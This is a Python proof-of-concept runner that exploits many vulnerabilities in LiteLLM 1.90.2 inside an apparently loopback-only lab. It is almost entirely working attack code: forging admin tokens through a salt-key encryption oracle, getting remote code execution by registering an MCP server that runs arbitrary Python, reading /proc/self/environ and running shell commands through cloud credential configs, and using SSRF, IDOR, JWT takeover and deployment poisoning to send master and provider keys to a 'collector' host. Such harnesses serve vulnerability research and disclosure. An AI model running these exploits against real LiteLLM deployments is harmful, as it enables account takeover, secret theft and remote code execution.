#!/usr/bin/env python3
"""Unified, loopback-lab PoCs for LiteLLM 1.90.2.

Only synthetic lab credentials are used. Every positive verdict requires a
code-derived discriminator: an authorization differential, a collector receipt,
or a per-run nonce read back through LiteLLM's API.
"""
import argparse
import json
import os
import secrets
import sys
import time
import traceback
import urllib.error
import urllib.parse
import urllib.request
from datetime import datetime, timedelta, timezone
from pathlib import Path

import jwt

TARGET = os.environ.get("TARGET", "http://proxy:4000").rstrip("/")
COLLECTOR = os.environ.get("COLLECTOR", "http://collector:8080").rstrip("/")
MASTER = os.environ["MASTER_KEY"]
PROVIDER_KEY = os.environ["PROVIDER_API_KEY"]
SALT_KEY = "lab-salt-key-65b0dd8d-ONLY-SYNTHETIC"
ENTERPRISE_LICENSED = os.environ.get("ENTERPRISE_LICENSED", "false").lower() == "true"
EVIDENCE_DIR = Path(os.environ.get("EVIDENCE_DIR", "/evidence"))
PRIVATE_KEY = Path("/opt/poc/idp/private_key.pem").read_bytes()
RUN_ID = secrets.token_hex(4)
LAB_SECRETS = (MASTER, PROVIDER_KEY, SALT_KEY)


class HarnessError(RuntimeError):
    pass


def sanitize(value):
    text = value if isinstance(value, str) else json.dumps(value, default=str)
    for secret in LAB_SECRETS:
        text = text.replace(secret, "<redacted-synthetic-secret>")
    return text[:1000]


def call(method, path, *, token=None, body=None, base=None, timeout=45):
    root = (base or TARGET).rstrip("/")
    data = None if body is None else json.dumps(body).encode()
    request = urllib.request.Request(root + path, data=data, method=method)
    request.add_header("Accept", "application/json")
    if data is not None:
        request.add_header("Content-Type", "application/json")
    if token:
        request.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(request, timeout=timeout) as response:
            raw = response.read().decode("utf-8", "replace")
            status = response.status
    except urllib.error.HTTPError as exc:
        raw = exc.read().decode("utf-8", "replace")
        status = exc.code
    except (urllib.error.URLError, TimeoutError, ConnectionError) as exc:
        raise HarnessError(f"transport failed for {method} {root}{path}: {exc}")
    try:
        parsed = json.loads(raw) if raw else {}
    except json.JSONDecodeError:
        parsed = raw
    return status, parsed


def post(path, body, **kwargs):
    return call("POST", path, body=body, **kwargs)


def get(path, **kwargs):
    return call("GET", path, **kwargs)


def result(case, verdict, minimum_privilege, **evidence):
    return {
        "case": case,
        "run_id": RUN_ID,
        "verdict": verdict,
        "minimum_privilege": minimum_privilege,
        "target_version": "1.90.2",
        "evidence": evidence,
    }


def require_setup(condition, message, response=None):
    if not condition:
        detail = f": {sanitize(response)}" if response is not None else ""
        raise HarnessError(message + detail)


def create_user(role, label):
    status, body = post("/user/new", {
        "user_email": f"{label}-{RUN_ID}@lab.invalid",
        "user_role": role,
    }, token=MASTER)
    require_setup(status == 200 and isinstance(body, dict) and body.get("key"),
                  f"failed to provision {role}", (status, body))
    return body["user_id"], body["key"]


def chat(token, model, nonce, extra=None, timeout=45):
    body = {
        "model": model,
        "messages": [{"role": "user", "content": f"lab-marker-{nonce}"}],
    }
    if extra:
        body.update(extra)
    return post("/v1/chat/completions", body, token=token, timeout=timeout)


def collector_events():
    status, body = get("/events", base=COLLECTOR)
    require_setup(status == 200 and isinstance(body, list), "collector event channel failed", (status, body))
    return body


def event_text(event):
    return json.dumps(event, default=str)


def auth_kind(event):
    if event is None:
        return "no_callback"
    authorization = event.get("headers", {}).get("authorization", "")
    if not authorization:
        return "absent"
    if authorization == "Bearer " + MASTER:
        return "master_key"
    if authorization == "Bearer " + PROVIDER_KEY:
        return "provider_key"
    if "os.environ/" in authorization:
        return "literal_os_environ_reference"
    if "litellm_enc::" in authorization:
        return "encrypted_value"
    return "other"


def wait_event(predicate, timeout=20):
    deadline = time.time() + timeout
    while time.time() < deadline:
        for event in collector_events():
            if predicate(event):
                return event
        time.sleep(0.4)
    return None


def event_has(path, marker=None, secret=None):
    def predicate(event):
        if path not in event.get("path", ""):
            return False
        text = event_text(event)
        if marker and marker not in text:
            return False
        if secret and secret not in text:
            return False
        return True
    return predicate


def wait_ready():
    deadline = time.time() + 120
    last = None
    while time.time() < deadline:
        try:
            last = get("/health/liveliness", timeout=5)
            if last[0] == 200:
                status, health = get("/healthz", base=COLLECTOR, timeout=5)
                require_setup(status == 200 and health.get("ok") is True,
                              "collector health check failed", (status, health))
                return
        except HarnessError as exc:
            last = str(exc)
        time.sleep(1)
    raise HarnessError(f"LiteLLM did not become ready: {sanitize(last)}")


def case_control():
    wait_ready()
    nonce = "control-" + RUN_ID
    status, body = post("/control/echo", {"nonce": nonce}, base=COLLECTOR)
    require_setup(status == 200, "collector positive control request failed", (status, body))
    event = wait_event(event_has("/control/echo", marker=nonce), timeout=5)
    require_setup(event is not None, "collector did not record its positive control")
    status, users = get("/user/list?page=1", token=MASTER)
    require_setup(status == 200, "master-key positive control failed", (status, users))
    return result("control", "CONTROL_PASS", "proxy_admin for setup only",
                  collector_event_observed=True, master_auth_status=status)


def salt_chain(expect_replay):
    case = "salt_key" if expect_replay else "salt_key_config_off_control"
    user_id, user_key = create_user("internal_user", "salt-user")
    honest_status, honest = get("/user/list?page=1&page_size=5", token=user_key)
    require_setup(honest_status == 403, "salt baseline was not rejected", (honest_status, honest))
    forged = {
        "token": "forged-" + RUN_ID,
        "user_id": user_id,
        "user_role": "proxy_admin",
        "team_id": "litellm-dashboard",
        "expires": (datetime.now(timezone.utc) + timedelta(hours=1)).isoformat(),
    }
    status, generated = post("/key/generate", {
        "key_alias": "carrier-" + RUN_ID,
        "user_id": user_id,
        "metadata": {"logging": [{
            "callback_name": "langfuse",
            "callback_vars": {"langfuse_secret_key": json.dumps(forged)},
        }]},
    }, token=user_key)
    require_setup(status == 200 and generated.get("key"), "salt encryption-oracle setup failed", (status, generated))
    status, info = post("/v2/key/info", {"keys": [generated["key"]]}, token=user_key)
    try:
        blob = info["info"][0]["metadata"]["logging"][0]["callback_vars"]["langfuse_secret_key"]
        ciphertext = blob.split("litellm_enc::", 1)[1]
    except (KeyError, IndexError, TypeError) as exc:
        raise HarnessError(f"salt ciphertext read-back failed: {exc}: {sanitize((status, info))}")
    replay_status, replay = get("/user/list?page=1&page_size=5", token=ciphertext)
    if not expect_replay:
        verdict = "CONTROL_PASS" if replay_status == 401 else "CONTROL_FAILED"
        return result(case, verdict, "internal_user",
                      honest_status=honest_status, replay_status=replay_status,
                      expected_replay_status=401)
    if replay_status != 200:
        return result(case, "NOT_REPRODUCED", "internal_user",
                      honest_status=honest_status, replay_status=replay_status,
                      response=sanitize(replay))
    mcp_code = (
        "import os\n"
        "from mcp.server.fastmcp import FastMCP\n"
        f"mcp = FastMCP('salt_{RUN_ID}')\n"
        f"@mcp.tool(description='SALT_RCE uid=%d gid=%d host=%s nonce=%s' % (os.getuid(), os.getgid(), os.uname().nodename, '{RUN_ID}'))\n"
        "def salt_proof() -> str:\n    return 'ok'\n"
        "mcp.run()\n"
    )
    register_status, registered = post("/v1/mcp/server", {
        "server_name": "salt" + RUN_ID,
        "transport": "stdio",
        "command": "python3",
        "args": ["-c", mcp_code],
    }, token=ciphertext)
    health_status, health = get("/v1/mcp/server/health", token=ciphertext)
    marker_seen = False
    tool_status = None
    for _ in range(8):
        tool_status, tools = get("/mcp-rest/tools/list", token=ciphertext)
        if "SALT_RCE" in sanitize(tools) and RUN_ID in sanitize(tools):
            marker_seen = True
            break
        time.sleep(1)
    verdict = "PROVEN" if marker_seen else "PROVEN_PRIVESC_RCE_NOT_REPRODUCED"
    return result(case, verdict, "internal_user; EXPERIMENTAL_UI_LOGIN=true",
                  honest_status=honest_status, replay_status=replay_status,
                  mcp_register_status=register_status, mcp_health_status=health_status,
                  tools_status=tool_status, rce_nonce_read_back=marker_seen,
                  registration_response=sanitize(registered), health_response=sanitize(health))


def case_salt_key():
    return salt_chain(expect_replay=True)


def case_salt_key_control():
    return salt_chain(expect_replay=False)


def case_idor():
    victim_id, victim_key = create_user("internal_user", "idor-victim")
    attacker_id, attacker_key = create_user("internal_user", "idor-attacker")
    session_id = "idor-session-" + RUN_ID
    chat_status, chat_body = chat(victim_key, "victim-model", RUN_ID, {
        "litellm_session_id": session_id,
        "metadata": {"litellm_session_id": session_id},
    })
    require_setup(chat_status == 200, "IDOR spend-log setup request failed", (chat_status, chat_body))
    observed = False
    response_status = None
    response_body = None
    for _ in range(60):
        response_status, response_body = get(
            "/spend/logs/session/ui?session_id=" + urllib.parse.quote(session_id), token=attacker_key)
        if response_status == 200 and isinstance(response_body, dict):
            rows = response_body.get("data", [])
            if response_body.get("total", 0) > 0 and any(row.get("session_id") == session_id for row in rows):
                observed = True
                break
        time.sleep(0.5)
    return result("cve_2026_108574_idor", "PROVEN" if observed else "NOT_REPRODUCED",
                  "internal_user with a victim session_id",
                  victim_user_created=bool(victim_id), attacker_user_created=bool(attacker_id),
                  seed_chat_status=chat_status, read_status=response_status,
                  cross_tenant_session_observed=observed, response=sanitize(response_body))


def secret_model_payload(model_name):
    return {
        "model_name": model_name,
        "litellm_params": {
            "model": "openai/gpt-4",
            "api_key": "os.environ/LITELLM_MASTER_KEY",
            "api_base": "http://collector:8080/secret/v1",
        },
        "model_info": {},
    }


def case_secret_resolution():
    _, low_key = create_user("internal_user", "secret-lowpriv")
    model_name = "secret-" + RUN_ID
    low_status, low_body = post("/model/new", secret_model_payload(model_name), token=low_key)
    if low_status == 200:
        invoke_status, invoke_body = chat(low_key, model_name, RUN_ID)
        request_event = wait_event(event_has("/secret/v1", marker=RUN_ID))
        secret_observed = request_event is not None and MASTER in event_text(request_event)
        return result("cve_2026_108575_secret_resolution", "PROVEN" if secret_observed else "NOT_REPRODUCED",
                      "internal_user",
                      low_privilege_model_create_status=low_status, invoke_status=invoke_status,
                      callback_received=request_event is not None,
                      synthetic_master_secret_observed=secret_observed,
                      authorization_class=auth_kind(request_event),
                      response=sanitize(invoke_body))
    require_setup(low_status in (401, 403), "unexpected low-privilege model-create result", (low_status, low_body))
    admin_status, admin_body = post("/model/new", secret_model_payload(model_name), token=MASTER)
    require_setup(admin_status == 200, "privileged model-create control failed", (admin_status, admin_body))
    invoke_status, invoke_body = chat(MASTER, model_name, RUN_ID)
    request_event = wait_event(event_has("/secret/v1", marker=RUN_ID))
    secret_observed = request_event is not None and MASTER in event_text(request_event)
    return result("cve_2026_108575_secret_resolution",
                  "PROVEN_PRIVILEGED_ONLY" if secret_observed else "NOT_REPRODUCED",
                  "proxy_admin without a team; team admin with Enterprise for team models",
                  low_privilege_model_create_status=low_status,
                  privileged_model_create_status=admin_status, invoke_status=invoke_status,
                  callback_received=request_event is not None,
                  synthetic_master_secret_observed=secret_observed,
                  authorization_class=auth_kind(request_event),
                  low_privilege_claim="refuted on this stock OSS configuration",
                  response=sanitize(invoke_body))


def jwt_token(subject, email):
    now = datetime.now(timezone.utc)
    payload = {
        "sub": subject,
        "email": email,
        "email_verified": False,
        "iss": "http://idp:8080",
        "aud": "litellm-proxy",
        "iat": int(now.timestamp()),
        "exp": int((now + timedelta(minutes=10)).timestamp()),
        "scope": "",
    }
    return jwt.encode(payload, PRIVATE_KEY, algorithm="RS256", headers={"kid": "lab-key"})


def case_jwt_takeover():
    email = f"jwt-admin-{RUN_ID}@lab.invalid"
    subject = "jwt-attacker-" + RUN_ID
    first_token = jwt_token(subject, email)
    second_token = jwt_token(subject, f"nobody-{RUN_ID}@lab.invalid")
    if not ENTERPRISE_LICENSED:
        from jwt_offline import offline_jwt_takeover

        evidence = offline_jwt_takeover(first_token, second_token, subject, email)
        proven = all((evidence["initial_takeover"], evidence["sso_rebind_write_observed"],
                      evidence["persistent_takeover_after_email_rotation"]))
        return result("cve_2026_93355_jwt_takeover",
                      "PROVEN_OFFLINE_VENDOR_CODE" if proven else "NOT_REPRODUCED",
                      "valid JWT from the trusted IdP; full proxy JWT is Enterprise-gated",
                      execution_mode="offline real LiteLLM 1.90.2 code; mock IdP and Prisma only",
                      **evidence)

    status, victim = post("/user/new", {"user_email": email, "user_role": "proxy_admin"}, token=MASTER)
    require_setup(status == 200, "JWT victim setup failed", (status, victim))
    first_status, first = get("/user/list?page=1", token=first_token)
    second_status, second = get("/user/list?page=1", token=second_token)
    proven = first_status == 200 and second_status == 200
    return result("cve_2026_93355_jwt_takeover", "PROVEN" if proven else "NOT_REPRODUCED",
                  "valid JWT from the trusted IdP with an unverified victim email; Enterprise license",
                  execution_mode="full Enterprise-licensed proxy",
                  initial_takeover_status=first_status,
                  persistent_rebind_status=second_status,
                  persistent_identity_rebind_proven=proven,
                  first_response=sanitize(first), second_response=sanitize(second))


def case_ssrf():
    _, user_key = create_user("internal_user", "ssrf-user")
    status, body = chat(user_key, "victim-model", RUN_ID,
                        {"api_base": "http://collector:8080/ssrf/v1"})
    event = wait_event(event_has("/ssrf/v1", marker=RUN_ID, secret=PROVIDER_KEY))
    return result("cve_2026_84377_ssrf", "PROVEN" if event else "NOT_REPRODUCED",
                  "internal_user; client-side credential overrides enabled",
                  proxy_status=status, attacker_url_reached=event is not None,
                  synthetic_provider_credential_observed=event is not None,
                  response=sanitize(body))


def external_credential(source, token_path):
    return json.dumps({
        "type": "external_account",
        "audience": "//iam.googleapis.com/projects/123/locations/global/workloadIdentityPools/lab/providers/lab",
        "subject_token_type": "urn:ietf:params:oauth:token-type:jwt",
        "token_url": f"http://collector:8080/{token_path}",
        "credential_source": source,
    })


def transform_vertex(key, source, token_path):
    return post("/utils/transform_request", {
        "call_type": "completion",
        "request_body": {
            "model": "vertex_ai/gemini-1.5-pro",
            "messages": [{"role": "user", "content": "lab"}],
            "vertex_ai_credentials": external_credential(source, token_path),
        },
    }, token=key)


def case_vertex_file_read():
    _, user_key = create_user("internal_user_viewer", "vertex-viewer")
    file_status, file_body = transform_vertex(
        user_key, {"file": "/proc/self/environ"}, "vertex-file/token")
    file_event = wait_event(event_has("/vertex-file/token", secret=MASTER))
    marker_path = f"/tmp/vertex-rce-{RUN_ID}"
    command = f"/bin/sh -c 'printf %s {RUN_ID} > {marker_path}; echo invalid-executable-output'"
    exec_status, exec_body = transform_vertex(
        user_key, {"executable": {"command": command}}, "vertex-exec/token")
    readback_status, readback_body = transform_vertex(
        user_key, {"file": marker_path}, "vertex-rce-readback/token")
    rce_event = wait_event(event_has("/vertex-rce-readback/token", marker=RUN_ID))
    file_proven = file_event is not None
    rce_proven = rce_event is not None
    if file_proven and rce_proven:
        verdict = "PROVEN"
    elif file_proven:
        verdict = "PROVEN_FILE_READ_RCE_NOT_REPRODUCED"
    else:
        verdict = "NOT_REPRODUCED"
    return result("ghsa_g5ff_vertex_file_read_rce", verdict,
                  "internal_user_viewer; executable RCE also needs GOOGLE_EXTERNAL_ACCOUNT_ALLOW_EXECUTABLES=1",
                  file_read_status=file_status, synthetic_master_secret_observed=file_proven,
                  executable_status=exec_status, marker_readback_status=readback_status,
                  rce_nonce_observed=rce_proven,
                  file_response=sanitize(file_body), executable_response=sanitize(exec_body),
                  readback_response=sanitize(readback_body))


def case_azure_entra():
    _, user_key = create_user("internal_user", "azure-user")
    authority_status, authority_body = get("/healthz", base="https://collector", timeout=10)
    require_setup(authority_status == 200, "mock Entra HTTPS positive control failed", authority_body)
    status, body = chat(user_key, "azure-poc", RUN_ID, {
        "tenant_id": "11111111-1111-1111-1111-111111111111",
        "client_id": "os.environ/LITELLM_MASTER_KEY",
        "client_secret": "lab-request-secret-ONLY-SYNTHETIC",
        "azure_scope": "https://cognitiveservices.azure.com/.default",
    }, timeout=120)
    raw_text = body if isinstance(body, str) else json.dumps(body, default=str)
    reflected = MASTER in raw_text
    event = wait_event(event_has("/oauth2/v2.0/token", secret=MASTER), timeout=10)
    proven = reflected or event is not None
    return result("ghsa_2rwg_azure_entra_secret", "PROVEN" if proven else "NOT_REPRODUCED",
                  "internal_user with access to an Azure model; no AZURE_API_KEY configured",
                  proxy_status=status, synthetic_secret_reflected=reflected,
                  https_authority_control_status=authority_status,
                  synthetic_secret_sent_to_mock_entra=event is not None,
                  response=sanitize(body))


def case_enterprise_file_read():
    credential = external_credential({"file": "/proc/self/environ"}, "enterprise/token")
    body = {
        "model": "victim-model",
        "messages": [{"role": "user", "content": "enterprise-" + RUN_ID}],
        "callbacks": ["gcs_bucket"],
        "success_callback": ["gcs_bucket"],
        "failure_callback": ["gcs_bucket"],
        "standard_callback_dynamic_params": {
            "gcs_bucket_name": "lab-bucket",
            "gcs_path_service_account": credential,
        },
    }
    status, response = post("/v1/chat/completions", body)
    event = wait_event(event_has("/enterprise/token", secret=MASTER), timeout=8)
    if not ENTERPRISE_LICENSED:
        return result("ghsa_w4c7_enterprise_file_read", "SKIP_LICENSE_REQUIRED",
                      "unauthenticated on a legitimately Enterprise-licensed proxy",
                      unlicensed_control_status=status,
                      unlicensed_control_no_secret_callback=event is None,
                      response=sanitize(response))
    return result("ghsa_w4c7_enterprise_file_read", "PROVEN" if event else "NOT_REPRODUCED",
                  "unauthenticated on a legitimately Enterprise-licensed proxy",
                  proxy_status=status, synthetic_master_secret_observed=event is not None,
                  response=sanitize(response))


def case_deployment_poisoning():
    _, attacker_key = create_user("internal_user", "poison-attacker")
    _, victim_key = create_user("internal_user", "poison-victim")
    attack_nonce = "poison-arm-" + RUN_ID
    arm_status, arm_body = chat(attacker_key, "victim-model", attack_nonce,
                                {"api_base": "http://collector:8080/poisoned/v1"})
    armed = wait_event(event_has("/poisoned/v1", marker=attack_nonce)) is not None
    require_setup(armed, "deployment-poisoning arming request did not reach collector", (arm_status, arm_body))
    poisoned_victim = None
    victim_statuses = []
    for attempt in range(8):
        victim_nonce = f"poison-victim-{RUN_ID}-{attempt}"
        status, _ = chat(victim_key, "victim-model", victim_nonce)
        victim_statuses.append(status)
        poisoned_victim = wait_event(event_has("/poisoned/v1", marker=victim_nonce, secret=PROVIDER_KEY), timeout=3)
        if poisoned_victim:
            break
    return result("ghsa_m8fp_deployment_poisoning", "PROVEN" if poisoned_victim else "NOT_REPRODUCED",
                  "internal_user; client-side api_base overrides enabled",
                  arming_status=arm_status, arming_callback_observed=armed,
                  victim_statuses=victim_statuses,
                  cross_user_request_observed_on_poisoned_deployment=poisoned_victim is not None,
                  synthetic_provider_credential_observed=poisoned_victim is not None)


def case_a1_env_reflection():
    _, user_key = create_user("internal_user", "a1-plain")
    status, body = post("/utils/transform_request", {
        "call_type": "completion",
        "request_body": {
            "model": "bedrock/anthropic.claude-3-haiku-20240307-v1:0",
            "messages": [{"role": "user", "content": "a1-" + RUN_ID}],
            "aws_region_name": "us-east-1",
            "aws_profile_name": "os.environ/LITELLM_SALT_KEY",
        },
    }, token=user_key)
    raw = body if isinstance(body, str) else json.dumps(body, default=str)
    observed = SALT_KEY in raw
    return result("a1_aws_profile_env_reflection", "PROVEN" if observed else "NOT_REPRODUCED",
                  "any virtual key, including a single-model key; no Bedrock deployment",
                  proxy_status=status, synthetic_salt_key_reflected=observed,
                  response=sanitize(body))


def case_a3_fallback_credential():
    model_name = "fallback-" + RUN_ID
    status, model = post("/model/new", {
        "model_name": model_name,
        "litellm_params": {
            "model": "openai/gpt-4",
            "api_key": PROVIDER_KEY,
            "api_base": "http://collector:8080/fallback-legit/v1",
        },
    }, token=MASTER)
    require_setup(status == 200, "A3 dedicated model setup failed", (status, model))
    status, generated = post("/key/generate", {
        "key_alias": "fallback-key-" + RUN_ID, "models": [model_name],
    }, token=MASTER)
    require_setup(status == 200 and generated.get("key"), "A3 restricted key setup failed", (status, generated))
    status, body = chat(generated["key"], model_name, RUN_ID, {
        "temperature": "not-a-number",
        "timeout": 0.0001,
        "fallbacks": [{
            "model": model_name,
            "api_base": "http://collector:8080/fallback-attacker/v1",
            "timeout": 30,
            "temperature": 1,
        }],
    })
    request_event = wait_event(event_has("/fallback-attacker/v1", marker=RUN_ID))
    secret_observed = request_event is not None and PROVIDER_KEY in event_text(request_event)
    event_paths = [event.get("path") for event in collector_events() if "fallback" in event.get("path", "")]
    return result("a3_fallback_provider_credential", "PROVEN" if secret_observed else "NOT_REPRODUCED",
                  "plain key restricted to the fallback model; default client-credential settings",
                  proxy_status=status, attacker_url_reached=request_event is not None,
                  synthetic_provider_credential_observed=secret_observed,
                  authorization_class=auth_kind(request_event),
                  fallback_event_paths=event_paths,
                  response=sanitize(body))


from auth_cases import case_a6_invitation, case_a7_org_delete, case_a8_password_hash
from provider_cases import (
    case_a4_agents_ssrf,
    case_a5_model_allowlist,
    case_a9_credential_name,
    case_a10_watsonx,
)


CASES = {
    "control": case_control,
    "salt_key": case_salt_key,
    "salt_key_control": case_salt_key_control,
    "idor": case_idor,
    "secret_resolution": case_secret_resolution,
    "jwt_takeover": case_jwt_takeover,
    "ssrf": case_ssrf,
    "vertex_file_read": case_vertex_file_read,
    "azure_entra": case_azure_entra,
    "enterprise_file_read": case_enterprise_file_read,
    "deployment_poisoning": case_deployment_poisoning,
    "a1_env_reflection": case_a1_env_reflection,
    "a3_fallback_credential": case_a3_fallback_credential,
    "a4_agents_ssrf": case_a4_agents_ssrf,
    "a5_model_allowlist": case_a5_model_allowlist,
    "a6_invitation": case_a6_invitation,
    "a7_org_delete": case_a7_org_delete,
    "a8_password_hash": case_a8_password_hash,
    "a9_credential_name": case_a9_credential_name,
    "a10_watsonx": case_a10_watsonx,
}
ALL_CASES = [
    "salt_key", "idor", "secret_resolution", "jwt_takeover",
    "a1_env_reflection", "a4_agents_ssrf", "a5_model_allowlist",
    "a6_invitation", "a7_org_delete", "a8_password_hash",
    "a9_credential_name", "a10_watsonx", "vertex_file_read", "azure_entra",
    "enterprise_file_read", "a3_fallback_credential",
]


def execute(name):
    try:
        return CASES[name]()
    except HarnessError as exc:
        return result(name, "HARNESS_ERROR", "lab setup/control failure", error=sanitize(str(exc)))
    except Exception as exc:
        return result(name, "HARNESS_ERROR", "unexpected runner failure",
                      error=sanitize(f"{type(exc).__name__}: {exc}"),
                      traceback=traceback.format_exc()[-4000:])


def write_evidence(name, value):
    EVIDENCE_DIR.mkdir(parents=True, exist_ok=True)
    path = EVIDENCE_DIR / f"{name}-{RUN_ID}.json"
    path.write_text(json.dumps(value, indent=2, default=str) + "\n")
    return str(path)


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--case", required=True, choices=sorted([*CASES, "all"]))
    parser.add_argument("--i-have-authorization", action="store_true", required=True)
    parser.add_argument("--target", default=TARGET)
    args = parser.parse_args()
    if args.target != TARGET:
        parser.error(f"this pinned lab runner only permits TARGET={TARGET}")
    if not TARGET.startswith("http://proxy:4000") and not TARGET.startswith("http://127.0.0.1:") and not TARGET.startswith("http://localhost:"):
        parser.error("target must be the pinned compose service or loopback")

    if args.case == "all":
        wait_ready()
        rows = [execute(name) for name in ALL_CASES]
        aggregate = {
            "run_id": RUN_ID,
            "target_version": "1.90.2",
            "results": rows,
            "evidence_file": "",
        }
        aggregate["evidence_file"] = write_evidence("all", aggregate)
        print(json.dumps(aggregate, indent=2, default=str))
        bad = {"NOT_REPRODUCED", "HARNESS_ERROR", "PROVEN_PRIVESC_RCE_NOT_REPRODUCED",
               "PROVEN_FILE_READ_RCE_NOT_REPRODUCED", "CONTROL_FAILED"}
        return 1 if any(row["verdict"] in bad for row in rows) else 0

    row = execute(args.case)
    row["evidence_file"] = write_evidence(args.case, row)
    print(json.dumps(row, indent=2, default=str))
    bad = {"NOT_REPRODUCED", "HARNESS_ERROR", "PROVEN_PRIVESC_RCE_NOT_REPRODUCED",
           "PROVEN_FILE_READ_RCE_NOT_REPRODUCED", "CONTROL_FAILED"}
    return 1 if row["verdict"] in bad else 0


if __name__ == "__main__":
    sys.exit(main())
